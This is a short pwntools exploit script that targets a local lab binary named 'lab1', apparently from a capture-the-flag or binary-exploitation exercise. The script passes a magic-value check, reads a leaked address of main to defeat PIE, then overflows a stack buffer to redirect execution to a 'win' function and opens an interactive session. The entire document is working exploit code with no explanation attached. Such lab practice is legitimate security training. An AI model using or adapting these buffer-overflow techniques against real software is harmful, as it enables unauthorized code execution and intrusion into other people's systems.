from pwn import *


binary = "./lab1"
elf = ELF(binary, checksec=False)

p = process(binary, env={"STACKVIEW": "0"})

magic = 0x1337c0decafebeef
p.recvuntil(b"Gate name (32 bytes): \n")
p.send(b"A" * 24 + p64(magic))

p.recvuntil(b"[gift] main @ ")
main_addr = int(p.recvline().strip(), 16)
elf.address = main_addr - elf.sym["main"]
print("PIE base:", hex(elf.address))

offset = 0x20 + 0x8
payload = b"A" * offset
payload += p64(elf.sym["win"])

p.recvuntil(b"Message: \n")
p.sendline(payload)
p.interactive()
